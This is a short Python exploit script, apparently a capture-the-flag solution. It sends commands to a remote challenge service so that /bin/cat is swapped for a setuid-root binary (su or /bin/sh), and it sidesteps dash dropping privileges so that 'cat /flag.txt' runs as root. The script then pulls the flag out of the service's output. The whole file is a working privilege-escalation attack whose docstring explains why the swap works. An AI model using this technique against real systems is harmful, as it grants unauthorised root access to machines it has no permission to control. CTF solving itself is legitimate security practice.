"""chmod-swapper: give a non-privilege-dropping binary the setuid bit.

dash drops euid when euid != ruid (no -p), so making /bin/sh setuid is not enough.
Swap /bin/cat with a 4755 binary (su on a fresh instance; /bin/sh if an earlier
attempt already moved su's bit there), then `cat /flag.txt` runs with euid 0.
usage: metis remote pipe RUN latest -- python3 -I chmod-swapper-2.py [B_PATH]
"""
import re, sys, time
b = sys.argv[1] if len(sys.argv) > 1 else "/usr/bin/su"
sys.stdout.write(f"/bin/cat\n{b}\n"); sys.stdout.flush()
time.sleep(1.5)
sys.stdout.write("cat /flag.txt; echo __END__\nexit\n"); sys.stdout.flush()
data = sys.stdin.read()
m = re.search(r"Alpaca\{[^}]*\}", data)
sys.stderr.write((m.group(0) if m else "no flag: " + data[-300:]) + "\n")
